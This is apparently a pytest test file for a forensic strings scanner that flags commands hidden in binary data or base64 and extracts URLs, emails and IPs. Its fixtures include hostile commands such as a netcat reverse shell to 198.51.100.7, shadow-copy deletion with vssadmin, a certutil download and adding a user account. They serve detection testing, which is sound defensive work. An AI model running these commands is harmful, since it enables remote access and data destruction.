from __future__ import annotations

import base64

import pytest

from eviforge.modules.strings import StringsModule, pages
from eviforge.modules.values import values_in, values_with_places

DATA = bytes(range(128, 256)) * 4


def titles(result: dict) -> list[tuple[str, str]]:
    return [(item["severity"], item["title"].split(" ", 1)[1]) for item in result["findings"]]


@pytest.mark.parametrize("text", [b"curlingsten", b"wgetch", b"application/x-powershell", b"WScript.Shell", b"Failed to get SDB tag for regsvr32", b"Please install curl or wget", b"/bin/bash", b"crontab"])
def test_the_name_of_a_program_is_not_a_command(look, text: bytes) -> None:
    assert look(StringsModule, ("a.bin", DATA + text + DATA))["findings"] == []


@pytest.mark.parametrize("text", [b"powershell -w hidden -c calc", b"cmd.exe /c del x.txt", b"curl https://files.example.net/a -o /tmp/a", b"rundll32 a.dll,Start", b"net user eve pass /add", b"nc -e /bin/sh 198.51.100.7 4444", b"certutil.exe -urlcache -f x y"])
def test_a_command_in_data_is_a_finding(look, text: bytes) -> None:
    result = look(StringsModule, ("a.bin", DATA + text + DATA))
    assert ("high", "contains commands") in titles(result)
    assert result["commands"] == [{"at": len(DATA), "text": text.decode()}]


@pytest.mark.parametrize(("text", "found"), [(b"cmd.exe /c start readme.txt", []), (b"vssadmin delete shadows /all /quiet", [("high", "contains the commands of an attack")])])
def test_programs_may_start_programs(look, text: bytes, found: list) -> None:
    assert titles(look(StringsModule, ("tool", b"\x7fELF" + DATA + text + DATA))) == found


def test_a_hidden_command_is_found_at_its_place(look) -> None:
    hidden = base64.b64encode("powershell -nop -c calc # one two three".encode("utf-16-le"))
    result = look(StringsModule, ("a.bin", DATA + b"first text" + DATA + hidden + DATA))
    assert ("high", "hides a command in base64") in titles(result)
    assert result["base64"] == [{"at": 2 * len(DATA) + 10, "text": "powershell -nop -c calc # one two three"}]


def test_the_place_is_right_for_the_letters_of_windows(tmp_path) -> None:
    file = tmp_path / "a.bin"
    file.write_bytes(DATA + b"first text" + DATA + "see https://files.example.net/a or write to sam@example.org".encode("utf-16-le") + DATA)
    (page,) = pages(file)
    start = 2 * len(DATA) + 10
    assert [(kind, value, page.place(at)) for kind, value, at in values_with_places(page.text)] == [
        ("url", "https://files.example.net/a", start + 8), ("domain", "files.example.net", start + 8), ("email", "sam@example.org", start + 88), ("domain", "example.org", start + 88)]


def test_every_value_in_a_text_is_found_once() -> None:
    text = "ftp://a.example.org, HTTPS://B.example.org/x?u=http://c.example.org view-source://nothing 198.51.100.7 1.2.3.4.5 300.1.1.1 <sam@example.org> a@b eve+x@mail.example.com@x.org " + "0123456789abcdef" * 2
    assert list(values_in(text)) == [
        ("url", "ftp://a.example.org"), ("domain", "a.example.org"), ("url", "HTTPS://B.example.org/x?u=http://c.example.org"), ("domain", "b.example.org"),
        ("email", "sam@example.org"), ("domain", "example.org"), ("email", "eve+x@mail.example.com"), ("domain", "mail.example.com"), ("ip", "198.51.100.7"), ("md5", "0123456789abcdef" * 2)]
    assert list(values_in("@" * 100_000 + "a@" * 100_000 + "b@example.org")) == [("email", "b@example.org"), ("domain", "example.org")]
